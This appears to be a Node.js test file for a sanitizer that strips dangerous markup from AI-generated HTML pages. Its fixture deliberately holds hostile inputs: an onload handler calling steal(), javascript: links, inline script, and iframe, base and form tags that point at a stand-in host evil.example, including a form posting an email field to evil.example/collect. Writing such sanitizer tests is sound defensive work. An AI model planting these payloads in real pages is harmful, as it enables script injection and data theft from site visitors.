'use strict';

// node server/services/designLifter/sanitize.test.js
const assert = require('assert');
const { sanitizePage } = require('./sanitize');

let failed = 0;
const test = (name, fn) => { try { fn(); console.log(`ok   ${name}`); } catch (e) { failed += 1; console.log(`FAIL ${name}\n     ${e.message}`); } };

const dirty = `Here is your page:\n\`\`\`html
<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Home</title>
<link rel="stylesheet" href="tokens.css">
<link rel="preconnect" href="https://fonts.gstatic.com">
<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter&display=swap">
<link rel="stylesheet" href="https://cdn.evil.example/x.css">
<link rel="icon" href="https://evil.example/i.png">
<style>@import url("https://evil.example/y.css"); @import url('https://fonts.googleapis.com/css2?family=Fraunces'); body { color: var(--color-text); }</style>
</head><body onload="steal()">
<header><nav><a href="javascript:alert(1)">Bad</a><a href="./about.html" onclick="x()">About</a></nav></header>
<script>alert(1)</script>
<iframe src="https://evil.example"></iframe><object data="x"></object><embed src="y"><base href="https://evil.example/">
<section style="background:url(https://evil.example/bg.jpg)"><img data-dl-slot="hero" src="placeholder" alt="Team"><img src="https://evil.example/p.jpg" srcset="x 2x"></section>
<form action="https://evil.example/collect"><input name="email"><button formaction="https://evil.example">Send</button></form>
</body></html>
\`\`\`\nHope that helps!`;
const out = sanitizePage(dirty);

test('one document with its doctype, the chatter around it gone', () => {
  assert.ok(out.startsWith('<!doctype html>\n<html'));
  assert.ok(!out.includes('Hope that helps') && !out.includes('Here is your page'));
});
test('scripts, frames, objects, embeds and base removed', () => {
  for (const bad of ['<script', 'alert(1)', '<iframe', '<object', '<embed', '<base']) assert.ok(!out.includes(bad), bad);
});
test('event handlers and javascript: links removed', () => {
  assert.ok(!/onload|onclick/i.test(out));
  assert.ok(!/javascript:/i.test(out));
  assert.ok(out.includes('href="./about.html"'));
});
test('external stylesheets removed; tokens.css and Google Fonts kept', () => {
  assert.ok(out.includes('href="tokens.css"'));
  assert.ok(out.includes('fonts.googleapis.com/css2?family=Inter'));
  assert.ok(out.includes('rel="preconnect"'));
  assert.ok(!out.includes('cdn.evil.example') && !out.includes('evil.example/y.css') && !out.includes('evil.example/i.png'));
  assert.ok(out.includes("fonts.googleapis.com/css2?family=Fraunces"), 'a Google Fonts @import stays');
});
test('pictures and backgrounds from the internet removed; slots kept; form has no action', () => {
  assert.ok(out.includes('data-dl-slot="hero"'));
  assert.ok(!out.includes('evil.example/p.jpg') && !out.includes('srcset') && !out.includes('bg.jpg'));
  assert.ok(!/action=|formaction/i.test(out));
  assert.ok(out.includes('<input name="email">'));
});

if (failed) { console.log(`\n${failed} failed`); process.exit(1); }
console.log('\nall passed');
